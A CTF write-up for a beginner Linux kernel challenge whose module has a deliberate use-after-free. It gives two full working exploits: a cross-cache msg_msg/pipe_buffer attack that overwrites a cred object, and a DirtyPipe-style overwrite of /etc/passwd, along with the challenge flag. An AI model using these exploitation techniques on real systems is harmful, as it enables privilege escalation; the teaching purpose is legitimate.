---
title: spray
date: 2027-1-1
tags: 
- pwn
- author-fs
categories: BlahajCTF 2025
---

by {% person fs %}

I wrote a linux kernel pwn challenge in 2025 but forgot to make an offical writeup for it so here it is (Happy new year). Some context for this challenge is that I wanted to introduce linux kernel pwn as a challenge for the ctf by giving a pretty basic UAF but I also wanted to try solving this challenge in the most convoluted way possible. I will share my solution (the hard way) and other normal soolutions.

deploy.sh
```sh
#!/bin/sh
qemu-system-x86_64 \
      -m 64M \
      -cpu qemu64,+smep,+smap \
      -kernel bzImage \
      -drive file=rootfs.ext2,format=raw \
      -drive file=flag.txt,format=raw,if=virtio \
      -snapshot \
      -nographic \
      -monitor /dev/null \
      -no-reboot \
      -smp 1 \
      -gdb tcp::1234 \
      -append "root=/dev/sda rw init=/init console=ttyS0 loglevel=3 pti=1 oops=panic panic=-1"
```
SRC CODE: 

```c
#include <linux/init.h>
#include <linux/module.h>
#include <linux/fs.h>
#include <linux/proc_fs.h>
#include <linux/printk.h>
#include <linux/slab.h>
#include <linux/miscdevice.h>
#include <linux/uaccess.h>


MODULE_LICENSE("GPL");
MODULE_AUTHOR("fs");
MODULE_DESCRIPTION("Spray Spray Spray");
MODULE_VERSION("1337");


#define WRITE 0xdead
#define READ 0xcafe
#define DESTROY 0x1337
#define CREATE 0x6767

struct msg{
    char buf[0x200-0x8];
};

typedef struct{
    char *data;
    int idx;
} msg_req;

static struct msg *msg_objs[0x400];
static int cnt;


static int dev_open(struct inode *inode, struct file *file);
static long dev_ioctl(struct file *file, unsigned int cmd, unsigned long arg);
static int dev_release(struct inode *inode, struct file *file);

static struct kmem_cache *message_cache;


static struct file_operations fops={
    .owner = THIS_MODULE,
    .open = dev_open,
    .unlocked_ioctl= dev_ioctl,
    .release = dev_release,
};

static struct miscdevice dev={
    .minor=MISC_DYNAMIC_MINOR,
    .name="spray",
    .fops=&fops,
};

static void mystruct_constructor(void *addr)
{
    memset(addr, 0, sizeof(struct msg));
}

static int __init mod_init(void){
    printk(KERN_INFO "Module initialized\n");
    if (misc_register(&dev)){
        printk(KERN_ERR "Failed to register device\n");
        return -EBUSY;
    }

    message_cache=kmem_cache_create("msg_cache",
        sizeof(struct msg),
        0, 
        SLAB_PANIC,
        mystruct_constructor
    );
    if (!message_cache){
        misc_deregister(&dev);
        return -ENOMEM;
    }
    return 0;

}

static long dev_ioctl(struct file *file, unsigned int cmd, unsigned long arg){
    msg_req msg_rq;
    if (copy_from_user(&msg_rq,(void *)arg,sizeof(msg_rq))){
        return -1;
    }
    if (msg_rq.idx < 0 || msg_rq.idx >= 0x400){
    return -EINVAL;}

    switch (cmd) {
        case CREATE:
            {
                struct msg *msg_obj;
		
		if (cnt>=0x400){
                    printk(KERN_INFO "count too much\n");
                    return -ENOMEM;
                }
                msg_obj=kmem_cache_alloc(message_cache,GFP_KERNEL);
                if (!msg_obj){
                    return -ENOMEM;
                }
		
                memset(msg_obj->buf, 0, sizeof(msg_obj->buf));
                file->private_data=msg_obj;
		        printk(KERN_INFO "Created message\n");
                msg_objs[msg_rq.idx]=msg_obj;
                cnt++;
                return 0;
            }
        case WRITE:
            {
		        struct msg *msg_obj=msg_objs[msg_rq.idx];
                if (msg_obj){
                    if (copy_from_user(msg_obj->buf, msg_rq.data,0x40)){
                        return -EFAULT;
                    }
                    printk(KERN_INFO "Write succeeded!\n");
                    return 0;
                }
                return -ENOENT;
            }
        case READ:
            {
		        struct msg *msg_obj=msg_objs[msg_rq.idx];
                if (msg_obj){
                    if (copy_to_user(msg_rq.data,msg_obj->buf,sizeof(msg_obj->buf))){
                        return -EFAULT;
                    }
                    printk(KERN_INFO "Read succeeded!\n");
                    return 0;
                }
                return -ENOENT;
            }
        case DESTROY:
            {
		        struct msg *msg_obj=msg_objs[msg_rq.idx];
                if (msg_obj){
                    kmem_cache_free(message_cache,msg_obj); 
                    return 0;
                }
                return -ENOENT;
            }
        default:
            return -ENOTTY;
        
    }
}

static int dev_open(struct inode *inode, struct file *file){
    printk(KERN_INFO "hello b!\n");
    file->private_data=NULL;
    return 0;
}



static int dev_release(struct inode *inode, struct file *file){
    printk(KERN_INFO "bye!!\n");
    return 0;
}

static void __exit mod_exit(void){
    if (message_cache){
        kmem_cache_destroy(message_cache);
    }
    misc_deregister(&dev);
    printk(KERN_INFO "module exiting!\n");
}

module_init(mod_init);
module_exit(mod_exit);
```

We see we are working with a private cache (message_cache) and we are also given a pretty clear UAF in DESTROY IOCTL. We can also see we are able to allocate a bunch of msg objects which is intentional because I wanted to introduce the concept of a cross-cache attack here. Trying to operate within the private cache is basically useless. We would need to cross into the kmalloc/kmalloc-cg caches if we wanted to do real damage to the kernel. Anyway, enough context. Let's look at the solve path (my bad if I can't go into detail of my solve path coz it's been more than 1 year since I wrote this challenge but I'll try my best)

Steps to pwn:

1) Perform a cross-cache attack and reallocate our UAF object as a msg_msg object in kmalloc-256 by spraying a lot of msg_msg objects at the end of the cross-cache attack with different msg_qids and content

2)  Using the read functionality provided by the module, check which msg_msg object does our UAF object overlap with (this will give us the index of the msg_qid we allocated our msg_msg object with)

3) Allocate a secondary msg_msg object (but wayyyy larger, we're talking >0x1200 bytes) so that a msg_msg object is created in kmalloc-1k and a msg_msgseg object is allocated in kmalloc-cg-1k (yes newer versions of linux kernel do not allocate msg_msg in cg caches anymore)

4) Using the read functionality to get our msg_msg header data and the write functionality, manipulate the msg_msg headers that our UAF object is overlapping with to modify the size of the msg_msg (m_ts) and set the next ptr to the secondary msg_msg object-0x8 bytes we created so we get a oob read into the kmalloc-1k cache and leak the metadata of our secondary msg_msg object

5) Spray a bunch of pipe_bufs objects in the kmalloc-cg-1k cache

6) We can then get the address of the msg_msgseg object created in the kmalloc-cg-1k and perform a second oob_read using the same method described in step 4 just that we set our next ptr to the msg_msgseg object

7) Now, with our oob read, hopefully we can also leak the pipe_bufs allocated in the kmalloc-cg-1k cache and leak one of the pipe_buf's page pointer

8) We can arb free this identified pipe_buf object by setting the next pointer of the msg_msg object we are overlapping with the pipe_buf objects address - 0x8 bytes and free the msg_msg

9) We can then spray a ton of skbuffs to reclaim this freed object so that we overwrite the LSB of the page pointer of the pipe_buf to 0x0 hoping that 2 pipe buffers share the same page

10) We can then enumerate through a bunch of read() calls on the pipe_buf to identify any 2 pipe_buf pointing to the same page

11) We now free the non-manipulated pipe_buf out of those 2 using close()

12) We then perform a setuid()+fork() spray to hope this page that we freed gets reclaimed by a cred object

13) Last step is to simply write into the manipulated pipe_buf a bunch of 0x0s to overwrite the uid fields of the cred object and gain root shell

The exploit script below more or less demonstrate those steps sequentially.

```c
#define _GNU_SOURCE

#include <sched.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/ioctl.h>
#include <fcntl.h>
#include <unistd.h>
#include <assert.h>
#include <string.h>
#include <stdbool.h>
#include <sys/wait.h>
#include <stdint.h>
#include <sys/msg.h>
#include <sys/socket.h>

#define CPU_PARTIAL 52
#define OBJS_PER_SLAB 8
#define PIPE_BUF_SPRAY 100
#define SETUID_SPRAY 0x50
#define CHILD_SPRAY 0x100
#define PRIMARY_TYPE 0x41
#define SECONDARY_TYPE 0x42
#define socket_num 0x4
#define NUM_SOCKETS 4
#define NUM_SKBUFFS 64

typedef unsigned long long u64;

int pipe_buf[PIPE_BUF_SPRAY * 4][2];

size_t skbuff_num = 32;
int sk_sockets[socket_num][2];
int ss[NUM_SOCKETS][2];

typedef struct spray_req
{
    unsigned long long ubuf;
    int idx_;
} spray_req;

struct msg
{
    long mtype;
    char mtext[0x4000];
};

struct pipe_buf_partial
{
    unsigned long long page;
    unsigned int offset;
    unsigned int len;
    unsigned long long pipe_buf_ops;
    unsigned int flags;
    unsigned long private;
};
typedef struct msg_msg
{
    u64 next;
    u64 prev;
    u64 m_type;
    u64 size;
    u64 next_msg_msgseg;
    u64 security_ptr;
} msg_msg;

void do_create(int fd, void *buf, int idx)
{
    spray_req req = {
        .ubuf = (unsigned long long)buf,
        .idx_ = idx};
    int ret = ioctl(fd, 0x6767, &req);
    assert(ret == 0);
}

void do_read(int fd, void *buf, int idx)
{
    spray_req req = {
        .ubuf = (unsigned long long)buf,
        .idx_ = idx};
    int ret = ioctl(fd, 0xcafe, &req);
    assert(ret == 0);
}

void do_write(int fd, void *buf, int idx)
{
    spray_req req = {
        .ubuf = (unsigned long long)buf,
        .idx_ = idx};
    int ret = ioctl(fd, 0xdead, &req);
    assert(ret == 0);
}

void destroy(int fd, void *buf, int idx)
{
    spray_req req = {
        .ubuf = (unsigned long long)buf,
        .idx_ = idx};
    int ret = ioctl(fd, 0x1337, &req);
    assert(ret == 0);
}

int open_dev()
{
    int fd = open("/dev/spray", O_RDWR);
    if (fd < 0)
    {
        perror("open");
        return -1;
    }
    return fd;
}

void build_msg_msg(struct msg_msg *msg, uint64_t m_list_next, bool i, bool isPrimary,
                   uint64_t m_list_prev, uint64_t m_ts, uint64_t next, uint64_t sec)
{
    msg->next = m_list_next;
    msg->prev = m_list_prev;
    msg->m_type = isPrimary ? PRIMARY_TYPE : SECONDARY_TYPE;
    if (i)
    {
        msg->m_type = 0;
    }
    msg->size = m_ts;
    msg->next_msg_msgseg = next;
    msg->security_ptr = sec;
}

void construct_partial_pipe_buf(struct pipe_buf_partial *ptr, unsigned long long p, unsigned long long o, unsigned int of, unsigned int len, unsigned int flags, unsigned long private)
{
    ptr->page = p;
    ptr->pipe_buf_ops = o;
    ptr->offset = of;
    ptr->flags = flags;
    ptr->private = private;
    ptr->len = len;
}

int spray_skbuff(int ss[NUM_SOCKETS][2], const void *buf, size_t size, int enabled)
{
    int cnt = 0;
    for (int i = 0; i < NUM_SOCKETS; i++)
    {
        int inn;
        if (enabled)
        {
            inn = 1;
        }
        else
        {
            inn = NUM_SKBUFFS;
        }
        for (int j = 0; j < inn; j++)
        {
            if (write(ss[i][0], buf, size) < 0)
            {
                perror("[-] write");
                return -1;
            }
        }
    }
    return 0;
}

void shell()
{
    for (int i = 0x0; i < CHILD_SPRAY; i++)
    {
        if (!fork())
        {
            while (getuid() != 0)
            {
            }
            system("/bin/sh");
        }
    }
    while (1)
    {
    };
}

void hex_print(void *buf, size_t size)
{
    for (size_t i = 0; i < size; i += 0x10)
    {
        printf("0x%016llx: ", (u64)buf + i);

        // Print first 8 bytes in little-endian
        printf("0x");
        for (int j = 7; j >= 0; j--) // Reverse order
            printf("%02x", ((unsigned char *)buf)[i + j]);

        printf(" ");

        // Print next 8 bytes in little-endian
        printf("0x");
        for (int j = 7; j >= 0; j--) // Reverse order
            printf("%02x", ((unsigned char *)buf)[i + 8 + j]);
        puts("");
    }
    puts("");
}

int main()
{
    /**pin task to cpu 0 */
    int track = 0;
    int cpu_to_pin = 0;
    char buf[0x400 - 0x8];
    memset(buf, 0x0, sizeof(buf));
    cpu_set_t mask;
    CPU_ZERO(&mask);
    CPU_SET(cpu_to_pin, &mask);
    if (sched_setaffinity(0, sizeof(cpu_set_t), &mask) == -1)
    {
        perror("failed");
        return -1;
    }
    for (int i = 0; i < NUM_SOCKETS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, ss[i]) < 0)
        {
            perror("[-] socketpair");
            exit(1);
        }
    }
    int fd = open("/dev/spray", O_RDWR);
    assert(fd >= 0);
    /** don't need to drain paritally free slabs because it's 0 */
    /** allocate around objs_per_slab*(1+cpu_partial) */
    printf("[*] Fill cpu_partial full slabs\n");
    for (int i = 0; i < (CPU_PARTIAL + 1) * OBJS_PER_SLAB; i++)
    {
        // fd_arr[i]=open("/dev/spray",O_RDWR);
        do_create(fd, buf, track);
        track++;
    }
    int next = (CPU_PARTIAL + 1) * OBJS_PER_SLAB;
    /** allocate around objs_per_slab-1 as pre-alloc objs */
    printf("[*] Allocate pre alloc objs\n");

    for (int i = 0; i < OBJS_PER_SLAB - 1; i++)
    {
        // fd_arr[200+i]=open("/dev/spray",O_RDWR);
        // assert(fd_arr[200+i]>=0);
        do_create(fd, buf, track);
        track++;
    }
    printf("[*] Create and free victim object\n");

    int victim = track;
    // fd_arr[207]=open("/dev/spray",O_RDWR);
    // assert(fd_arr[207]>=0);
    do_create(fd, buf, track); // victim obj
    destroy(fd, buf, track);
    track++;
    printf("[*] Allocate post alloc objects\n");

    /**allocate objs_per_slab+1 as post_alloc_objs */
    for (int i = 0; i < OBJS_PER_SLAB + 1; i++)
    {
        // fd_arr[208+i]=open("/dev/spray",O_RDWR);
        // assert(fd_arr[208+i]>=0);
        do_create(fd, buf, track);
        track++;
    }
    track = ((CPU_PARTIAL + 1) * OBJS_PER_SLAB);
    printf("[*] Free all post and pre alloc objects\n");

    /** free all pre_alloc and post_alloc_objects */
    for (int i = 0; i < OBJS_PER_SLAB - 1; i++)
    {
        destroy(fd, buf, track);
        track++;
    }
    track += 1;
    for (int i = 0; i < OBJS_PER_SLAB + 1; i++)
    {
        destroy(fd, buf, track);
        track++;
    }
    printf("[*] Fill the percpu partial list\n");

    for (int i = 0; i < CPU_PARTIAL - 1; i++)
    {
        destroy(fd, buf, OBJS_PER_SLAB * i);
    }
    printf("[*] Trigger flushing of victim slab\n");

    destroy(fd, buf, OBJS_PER_SLAB * CPU_PARTIAL);
    char msg_buf[0x1300];
    int msg_qid[500];
    printf("victim idx: %d\n", victim);
    printf("[*] Cross-cache into kmalloc-256\n");
    for (int i = 0; i < 400; i++)
    {
        msg_qid[i] = msgget(IPC_PRIVATE, (0666 | IPC_CREAT));
        *(long *)msg_buf = 0x41;
        memset(msg_buf + 0x8, i, 0xc0 - 0x8);
        msgsnd(msg_qid[i], &msg_buf, 0xc0, 0);
    }
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    printf("[*] Let's spray some pipe_bufs beforehand to saturate the kmalloc-1k-cache\n");
    for (int i = 0; i < PIPE_BUF_SPRAY * 4; i++)
    {
        if (pipe(pipe_buf[i]) < 0)
        {
            perror("pipe buf");
        }
        int id = 12345 + i;
        write(pipe_buf[i][1], &id, sizeof(id));
    }
    printf("[*] Let's allocate a secondary msg in kmalloc-1k cache\n");
    char msg_dx = *(char *)(buf + 0x30);
    printf("MSG IDX: %d\n", msg_dx);
    *(long *)msg_buf = 0x42;
    memset(msg_buf + 0x8, 0xc1, 0x1300 - 0x8);
    msgsnd(msg_qid[msg_dx], &msg_buf, 0x1300 - 0x30, 0);
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    printf("[*] Let's now manipulate the headers of our primary msg\n");
    char secondary_buf[0xc0];
    memset(secondary_buf, msg_dx, sizeof(secondary_buf));
    build_msg_msg((void *)secondary_buf,
                  0x0,
                  true,
                  true,
                  0x0,
                  0x1100,
                  (*(u64 *)(buf)) + 0x10 - 0x20,
                  *(u64 *)(buf + 0x28));
    do_write(fd, secondary_buf, victim);
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    struct msg rcv;
    printf("[*] Leak msg in kmalloc-1k-cache\n");
    ssize_t num_bytes_recvd = msgrcv(msg_qid[msg_dx], rcv.mtext, 0x1100, 0, MSG_COPY | MSG_NOERROR | IPC_NOWAIT);
    assert(num_bytes_recvd >= 0);
    hex_print(rcv.mtext, 0x1100);
    u64 target_msg = *(u64 *)(rcv.mtext + 0x1000);
    u64 prev = *(u64 *)(rcv.mtext + 0x1000 - (0x8 * 3));
    u64 next2 = *(u64 *)(rcv.mtext + 0x1000 - (0x8 * 4));
    u64 type = *(u64 *)(rcv.mtext + 0x1000 - (0x8 * 2));
    u64 size = *(u64 *)(rcv.mtext + 0x1000 - (0x8));
    printf("[^] Target message: %llx\n", target_msg);
    build_msg_msg((void *)secondary_buf,
                  0x0,
                  true,
                  true,
                  0x0,
                  0x2000,
                  target_msg - 0x10,
                  0x0);
    do_write(fd, secondary_buf, victim);
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    printf("[*] Leak msg in kmalloc-cg-1k-cache and defeat kaslr via pipe_buf\n");
    num_bytes_recvd = msgrcv(msg_qid[msg_dx], rcv.mtext, 0x2000, 0, MSG_COPY | MSG_NOERROR | IPC_NOWAIT);
    assert(num_bytes_recvd >= 0);
    hex_print(rcv.mtext, 0x2000);
    u64 pipe_buf_page = *(u64 *)(rcv.mtext + 0x13e0 + 0x400);
    unsigned int offset = *(unsigned int *)(rcv.mtext + 0x13e8 + 0x400);
    unsigned int len = *(unsigned int *)(rcv.mtext + 0x13ec + 0x400);
    u64 ops = *(u64 *)(rcv.mtext + 0x13f0 + 0x400);
    unsigned int flags = *(unsigned int *)(rcv.mtext + 0x13f8 + 0x400);
    unsigned long private = *(unsigned int *)(rcv.mtext + 0x13fc + 0x400);

    // i mean realistically i should scan but im lazy so this actually doesnt affect reliability of exploit
    printf("[^] Pipe_buf page: %llx\n", pipe_buf_page);
    printf("[*] Try to free a fake msg_msgseg\n");
    build_msg_msg((void *)secondary_buf,
                  next2,
                  false,
                  false,
                  prev,
                  size,
                  target_msg + 0x3d0 + 0x20 + 0x400,
                  0x0);

    do_write(fd, secondary_buf, victim);
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    // sleep(20);
    num_bytes_recvd = msgrcv(msg_qid[msg_dx], rcv.mtext, size, SECONDARY_TYPE, MSG_NOERROR | IPC_NOWAIT);
    assert(num_bytes_recvd >= 0);
    do_read(fd, buf, victim);
    hex_print(buf, 0xc0);
    printf("[*] Spray skbuffs?\n");
    char secondarry_buf[0x400 - 0x140];
    memset(secondarry_buf, 0x0, sizeof(secondarry_buf));
    pipe_buf_page &= ~0xff;
    construct_partial_pipe_buf((void *)(secondarry_buf + 0x10), pipe_buf_page, ops, offset, len, flags, private);
    // memset(secondarry_buf, 0x41, sizeof(secondarry_buf));
    spray_skbuff(ss, secondarry_buf, sizeof(secondarry_buf), 0);
    printf("[*] Find overlapping page if exists\n");
    int nums[400];
    int cnt = 0;
    bool found = false;
    int idx1 = 0;
    int idx2 = 0;
    int final_id = 0;
    int real = 0;
    int fake = 0;
    for (int i = 0; i < 400; i++)
    {
        int id = 1;
        read(pipe_buf[i][0], &id, sizeof(int));
        printf("num: %llx\n", id);
        for (int j = 0; j < cnt; j++)
        {
            if (nums[j] == id)
            {
                printf("found DUPLICATE! %d %d %d\n", i, j, id);
                idx1 = i;
                idx2 = j;
                final_id = id;
                found = true;
                break;
            }
        }
        if (found)
        {
            break;
        }
        nums[i] = id;
        cnt++;
    }
    if (!found)
    {
        printf("FAILED!\n");
        exit(-1);
    }
    if (final_id - 12345 == idx1)
    {
        fake = idx2;
        real = idx1;
    }
    else
    {
        fake = idx1;
        real = idx2;
    }
    close(pipe_buf[real][1]);
    close(pipe_buf[real][0]);
    for (int i = 0; i < SETUID_SPRAY; i++)
    {
        setuid(1000);
    }
    char buf2[0x20];
    memset(buf2, 0x0, sizeof(buf2));
    sleep(10);
    if (!fork())
    {
        shell();
    }
    sleep(1);
    printf("[*] overwrite cred\n");
    buf2[0] = 0x2;
    write(pipe_buf[fake][1], buf2, sizeof(buf2));
    sleep(40);
    printf("[*] The great sleep\n");
    sleep(100);
    return 0;
}
```

While that may be a bit of a doozy to read through, here's a simpler solution you could do.

```c
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/if_packet.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/types.h>
#include <sys/timerfd.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/socket.h>
#include <sys/xattr.h>

#define DO_CREATE    0x6767 
#define DO_READ      0xcafe 
#define DO_WRITE     0xdead 
#define DO_DESTROY   0x1337

// Global variables
#define PAGE_SIZE 4096
int fd = 0; 
int passwd_fd = 0; 

struct req {
    uint64_t data;
    int      idx;
};

// Module functions
int do_create(int idx, char * data) {
    struct req req; 
    req.idx = idx; 
    req.data = (uint64_t) data; 
    
    if (ioctl(fd, DO_CREATE, &req) < 0) {
        perror("[!] Create failed");
        return -1;
    }
    //printf("[+] Performed create\n");
    return 0;
}

int do_write(int idx, char * data) { // Note that we can only write 0x40 bytes
    struct req req; 
    req.idx = idx; 
    req.data = (uint64_t) data; 
    
    if (ioctl(fd, DO_WRITE, &req) < 0) {
        perror("[!] Write failed");
        return -1;
    }
    printf("[+] Performed write\n");
    return 0;
}

int do_read(int idx, char * data) { // We can read the entire buffer though
    struct req req; 
    req.idx = idx; 
    req.data = (uint64_t) data; 
    
    if (ioctl(fd, DO_READ, &req) < 0) {
        perror("[!] Read failed");
        return -1;
    }
    printf("[+] Performed read\n");
    return 0;
}

int do_destroy(uint64_t idx) { // Trigger point
    struct req req; 
    req.idx = idx; 
    req.data = 0x0; 
    
    if (ioctl(fd, DO_DESTROY, &req) < 0) {
        perror("[!] Destroy failed");
        return -1;
    }
    //printf("[+] Performed destroy\n");
    return 0;
}

// PIPE BUFFER STUFF
#define NUM_PIPEFDS 0x150
int pipefd[NUM_PIPEFDS][2];

struct pipe_buffer {
  uint64_t page;
  uint32_t offset;
  uint32_t len;
  uint64_t ops;
  uint32_t flags;
  uint32_t pad;
  uint64_t private;
};

struct pipe_buf_operations {
  uint64_t confirm;
  uint64_t release;
  uint64_t steal;
  uint64_t get;
};

// Exploit things
#define NUM_SPRAY 0x100
#define NUM_SPRAY2 0x100
uint64_t text_base = 0x0; 

// Helper functions
void debug() {
    printf("========= PRESS ENTER =========\n");
    getchar();
}

int main(void) {
    int ret = 0x0; 

    // STAGE 1: SETUP
    printf("STAGE 1: SETUP\n"); 
    
    // CPU setaffinity
    cpu_set_t cpu;
    CPU_ZERO(&cpu);
    CPU_SET(0, &cpu);
    if (sched_setaffinity(0, sizeof(cpu_set_t), &cpu)) {
        perror("sched_setaffinity");
        exit(-1);
    }
    
    // Set up pipe buffers
    struct pipe_buffer fake_pipe; 
    printf("[+] Prepare pipe_buf spray by allocating 1024 size objects\n"); 
    for (int i = 0; i < NUM_PIPEFDS; i++) {
        if (pipe(pipefd[i]) < 0) {
            perror("[!] pipe");
            exit(-1);
        }
    } 
    
    // Open /etc/passwd
    printf("[+] Open /etc/passwd\n"); 
	passwd_fd = open("/etc/passwd", O_RDONLY);
	if (passwd_fd < 0) {
		perror("[!] open");
		exit(-1); 
	}

    // Open device
    printf("[+] Opening device\n");
    if ((fd = open("/dev/spray", O_RDONLY)) < 0) {
        perror("[!] Failed to open miscdevice");
        exit(-1);
    }
    
    // STAGE 2: TRIGGER
    printf("STAGE 2: TRIGGER\n"); 
    
    char buf[0x200]; 
    char buf2[0x200];
    memset(buf, 0x41, sizeof(buf)); 
    
    // Initial spray
    printf("[+] Perform initial spray\n"); 
    for (int i = 0; i < NUM_SPRAY; i++) {
        do_create(i, buf); 
    }
    sleep(1); 
    
    // Trigger point
    printf("[+] Free the entire slab\n"); 
    for (int i = 0; i < NUM_SPRAY; i++) {
        do_destroy(i); 
    }
    
    // Spray pipe to cross cache
    printf("[+] Cross cache pipe size reallocation spray\n");
    for (int i = 0; i < NUM_PIPEFDS; i++) {
        loff_t file_offset = 0x0; 
        
        ret = fcntl(pipefd[i][1], F_SETPIPE_SZ, PAGE_SIZE * 8);
        if (ret != PAGE_SIZE * 8) {
            perror("[!] fcntl"); 
        }

        ret = splice(passwd_fd, &file_offset, pipefd[i][1], NULL, 1, 0); 
        if (ret < 0 || ret == 0x0) {
            perror("[!] splice"); 
        }
        
    }
    sleep(1); 
    
    printf("STAGE 3: DIRTYPIPE\n");
    
    // Read normal pipe
    printf("[+] Read normal pipe info from object 0\n"); 
    memset(buf, 0x0, sizeof(buf)); 
    do_read(0, buf); 
    
    printf("[+] pipe_buf at position 0\n"); 
    for (int i = 0; i < 0x10; i++) {
        printf("%d: 0x%llx\n", i, ((unsigned long *)buf)[i]); 
    }
    
    // Corrupt the pipe object
    printf("[+] Corrupt the pipe object\n"); 
    memcpy(&fake_pipe, buf, sizeof(fake_pipe)); 
    fake_pipe.flags = 0x10; 
    fake_pipe.offset = 0; 
    fake_pipe.len = 0; 
    memcpy(buf, &fake_pipe, sizeof(fake_pipe)); 
    do_write(0, buf); 
    
    // Corrupt /etc/passwd
    printf("[+] Corrupt /etc/passwd\n"); 
    for (int i = 0; i < NUM_PIPEFDS; i++) {
        char catcatcat[] = "root:$1$KHAVTUKO$GU3BysPeNf8W7hDrzo0bu/:0:0:root:/root:/bin/sh\nuser:x:1000:1000:Linux User,,,:/home/user:/bin/sh";
        write(pipefd[i][1], catcatcat, sizeof(catcatcat));
    }
    
    // Check 
    char content[0x80];
    memset(&content, 0, sizeof(content)); 
    printf("[+] Check contents of /etc/passwd\n"); 
    if (read(passwd_fd, content, 0x80) < 0) {
        perror("[!] read failed");        
    }
    printf("%s\n", content);
    
    printf("[+] Log in with root:catcatcat\n"); 

    if (!fork()) {
        char *argv[] = {"/bin/sh", NULL};
        execve("/bin/sh", argv, NULL);
    }
    
    return 0; 
}

// Extract array addr from this instruction: 0xffffffffc00000f4
// Tends to be here: 0xffffffffc0201600
```
This solution is basically cross-cache + dirtypipe to get shell which I will not go into detail but feel free to refer to either solution. 

Anyway, there are many ways to get shell for this challenge by utilising different linux objects since there aren't many restrictions in this challenge (meant to be beginner friendly) but hopefully you learnt a thing or 2 abt the kernel. The flag is `blahaj{all_roads_lead_to_rome_insert_rabbit_pointing_at_watch_gif}`


